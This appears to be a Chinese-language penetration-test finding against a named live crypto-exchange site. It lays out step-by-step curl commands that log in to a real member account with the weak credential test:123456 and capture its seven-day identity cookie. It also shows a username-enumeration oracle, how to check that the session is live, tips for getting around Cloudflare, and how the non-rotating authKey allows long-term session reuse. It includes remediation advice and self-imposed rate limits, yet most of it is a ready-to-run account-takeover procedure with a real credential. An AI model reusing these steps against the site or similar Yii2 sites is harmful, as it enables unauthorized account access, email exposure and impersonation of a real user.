# 24xbtc.net /login 真实账号弱凭据 test:123456 → UID=2 持久身份会话接管

## 0. 结论与危害定位

Yii2 换汇所（обменник）的前台登录表单 `POST /login` 对**真实账号 `test`** 直接接受弱口令 `123456`，
匿名一次提交即通过，服务端签发 `_identity-site` 持久身份 Cookie（payload 内 `user_id=2`，有效期 `604800` 秒）。

- 两次**完全独立**的全流程（全新 TCP 会话 + 全新 CSRF）均返回 `302 → /referral`，下发的 `_identity-site` 载荷逐字节一致
  （authKey 是账号级静态值）→ **确定性可复现**，不是偶发/风控误判。
- 登录后 `/settings` 回显该账号的真实用户名与**真实注册邮箱** → 真实账号接管 + 邮箱暴露，
  并可据此走 `/request-password-reset` 或社工客服（客服按订单号 + 账号身份处理资金）→ **身份冒用面**。
- **不是后台会话**：该账号为普通会员级（§5 的 45 条路由差分 DIFF=0）。写报告时不要升格为"拿到管理后台"。

## 1. 前置条件

| 项 | 要求 |
|---|---|
| 凭据 | 零（匿名） |
| 目标 | `https://24xbtc.net`（Cloudflare 前置）；直连源站 `<ORIGIN_IP>:443` + `SNI/Host=24xbtc.net` 同样成立 |
| 已知用户名 | **必须有**：`test`。盲打用户名成本高，先用 §4 的注册唯一性校验零成本判定 |
| 验证码 | 无 |
| CSRF | 有，但**不是门槛**——同一会话内自取即可 |

## 2. 复现步骤（curl）

```bash
H='https://24xbtc.net'
UA='Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/130.0.0.0 Safari/537.36'
# 源站直连时追加：--resolve 24xbtc.net:443:<ORIGIN_IP>
```

### 步骤 1：取登录页 + CSRF（同一个 cookie jar）

```bash
curl -sk --noproxy '*' -A "$UA" -c jar.txt "$H/login" -o login.html
CSRF=$(grep -oE 'name="_csrf-site" value="[^"]+' login.html | head -1 | sed 's/.*value="//')
echo "CSRF=${CSRF:0:16}..."
```

期望：`HTTP/1.1 200`，`resp_len≈31313B`（长度随语言/汇率浮动，量级对即可）；
响应同时下发 `Set-Cookie: _csrf-site=<40 hex>...; path=/; HttpOnly; SameSite=Lax`，
页面里另有 `<input type="hidden" name="_csrf-site" value="<40 hex>...">`。

> Yii2 的 CSRF 是 masked token：**Cookie 值与表单值本来就不相同**，两个都要保留（不要以为是取错了值）。
> 会话 Cookie 里通常还有 `advanced-site=<26 位 [a-z0-9]>` 与 `language`，一并留在 jar 里即可。

### 步骤 2：提交弱凭据（一次）

```bash
curl -sk --noproxy '*' -A "$UA" -b jar.txt -c jar.txt -o /dev/null -D hdr.txt \
  --data-urlencode "_csrf-site=$CSRF" \
  --data-urlencode "LoginForm[login]=test" \
  --data-urlencode "LoginForm[password]=123456" \
  --data-urlencode "LoginForm[remember_me]=1" \
  "$H/login"
grep -iE '^(HTTP/|location:|set-cookie: _identity-site)' hdr.txt
```

**成功回包（判据）**

```
HTTP/1.1 302
Content-Length: 0
Location: https://24xbtc.net/referral
Set-Cookie: _identity-site=<40hex>:2:{i:0;s:14:"_identity-site";i:1;s:45:"[2,"<AUTH_KEY>",604800]";}; expires=...; Max-Age=604800; path=/; HttpOnly; SameSite=Lax
```

`_identity-site` url-decode 后是 PHP 序列化串，`i:1` 里的三元组即
`[user_id, authKey, duration]` → 本例 `<user_id=2, authKey=<40 char 静态值>, 604800>`。

**失败回包（对照）**：`HTTP/1.1 200`，正文 `≈31417B`，含
`Неверное имя пользователя или пароль`（"用户名或口令错误"），且无 `_identity-site`。

### 步骤 3：验活（证明会话真实可用，而不是只拿了个 302）

```bash
curl -sk --noproxy '*' -A "$UA" -b jar.txt "$H/settings" | grep -E 'value="test|"@|logout'
curl -sk --noproxy '*' -A "$UA" -b jar.txt "$H/withdrawal" | grep -oE 'data-current-balance="[^"]*"'
curl -sk --noproxy '*' -A "$UA" -b jar.txt "$H/referral"   | grep -oE 'https://24xbtc.net/\?rid=[A-Za-z0-9_-]+'
```

期望（同一站点量级）：

| 路径 | 状态 | 长度 | 关键回显 |
|---|---|---|---|
| `/settings` | 200 | ≈34281B | `title=Личные данные`、`value="test"`、真实注册邮箱、`/account/account/logout` |
| `/withdrawal` | 200 | ≈44141B | `title=Вывод средств`、`data-current-balance="0"` |
| `/referral` | 200 | ≈34027B | `title=Реферальная программа`、`https://24xbtc.net/?rid=<推广码>` |

三页均出现退出链接（`/account/account/logout`）即会话有效。

## 3. 判据速查

| 现象 | 判定 |
|---|---|
| `302` + `Location: /referral` + `Set-Cookie: _identity-site` | ✅ 登录成功 |
| `200` + 正文 `Неверное имя пользователя или пароль` | ❌ 口令错 / 用户名不存在（两者文案同形，不区分） |
| `400` + Yii2 数据校验失败页 | ❌ CSRF/Cookie 未复用同一会话 |
| `403` + Cloudflare 质询页 | ❌ 走了被墙的出口或 UA 过假 → 换直连/换 UA |

## 4. 找真实用户名：/register 的 Yii2 AJAX 唯一性校验（零成本 oracle）

盲打用户名是最常见的浪费点。该站注册表单对用户名做 AJAX 唯一性校验，**无需提交完整注册**：

```bash
curl -sk --noproxy '*' -A "$UA" -X POST "$H/register" \
  -H 'X-Requested-With: XMLHttpRequest' \
  --data-urlencode "_csrf-site=$CSRF" \
  --data-urlencode "RegisterForm[login]=test" | wc -c
```

- 已存在 → `200`，`≈431B`，JSON 内含 `Этот "Логин" уже занят`（该登录名已被占用）
- 不存在 → `200`，`≈364B`，无上述键（可注册）

抽查 `admin/administrator/manager/operator/support/root/demo` 均为 364B（不存在），
故 `test` 是本站唯一已知真实用户名——这也解释了为什么"随手试 test:123456"能命中。

## 5. 权限边界（必须做，否则会误报成"拿到后台"）

拿到会话后，用 **test 会话 vs 匿名会话** 对同一批候选路由做双发对照，逐字节比 `status + body 长度 + md5`：

```
/admin /backend /manager /panel /dashboard /crm /office /operator /gii /debug
/exchanger/{admin,orders,order,list}
/account/{admin,users,order,orders} /account/account/{admin,users,orders}
/user/* /users /settings/admin /referral/admin /withdrawal/{admin,list}
/payment/admin /finance /stat /statistics /report /export
```

实测 45 条：**DIFF COUNT = 0**（两侧同为 404/403，同码同长度，仅 Host 长度差 ±4B）。
`/settings` 与自注册普通账号的页面逐行 diff 也是 **0 行**，导航仅 4 项。

→ 结论：`test` 是 **UID=2 的早期注册测试号、普通会员**，登录不带来后台或他人数据入口。
危害应精确定位为"真实账号接管 + 真实邮箱暴露 + 客服侧身份冒用面"。

## 6. 失败时的常见原因（按命中率排序）

1. **CSRF/Cookie 跨会话混用**：拿 A 会话的 `_csrf-site` 去配 B 会话的 Cookie → 恒 400。必须 `-c/-b` 同一个 jar。
2. **只发 Cookie 不发表单字段**（或反之）：Yii2 两者都校验。
3. **`LoginForm[login]` 被 URL 编码成 `LoginForm%5Blogin%5D`**：部分客户端会做二次编码 → 服务端收不到字段 → 表现为"用户名或口令错误"的假阴性。用 `--data-urlencode` 只编码值不编码键名。
4. **加 `-L` 追 302**：会跟到 `/referral` 拿 200 页面，看起来"没差别"；成功与否只能看**响应头**。
5. **走平台 mitm 代理**：该域经代理会 TLS 异常/响应被改写 → 全阴性。一律 `--noproxy '*'`，必要时 `--resolve` 固定源站。
6. **口令预算超限**：单入口 ≤50 发 / ≤5 分钟，命中即停。本条目证据是 1 组 + 1 组复现确认，共 2.5s。
7. **换 IP 后回落 200 失败**：先怀疑 Cloudflare 质询页而非口令失效（看正文是不是俄语错误文案）。

## 7. 可复用的附加结论

- `_identity-site` 的 authKey 是**账号级静态值**：同一账号任意时刻登录，Cookie 载荷逐字节相同 →
  一次拿到会话即可长期复用（`Max-Age=604800`，7 天），且**改密不轮换 authKey、不吊销既有会话**
  （同任务另一条 finding 已单独验证）→ 这类站的"改密止损"不成立，接管后应直接封号/禁用。
- 该 cookie 是 Yii2 标准 `_identity-<appId>` 形态，payload 直接暴露 `user_id` 与 `authKey` →
  凡是 `Set-Cookie: _identity-*` 的 Yii2 站，都可按此结构快速读出"这是几号用户"。
- 产品侧修复建议：对该账号强制重置口令 + 加登录失败锁定/验证码；`authKey` 在改密时轮换。

## 8. 合规边界

口令类只做**弱凭据验证**：单入口 ≤50 发 / ≤5 分钟，不做字典、不做强度枚举、不做 DoS，命中即停。
本条全程 2 组口令提交（1 组命中 + 1 组复现），串行 1.2s 间隔，未触碰其他账号。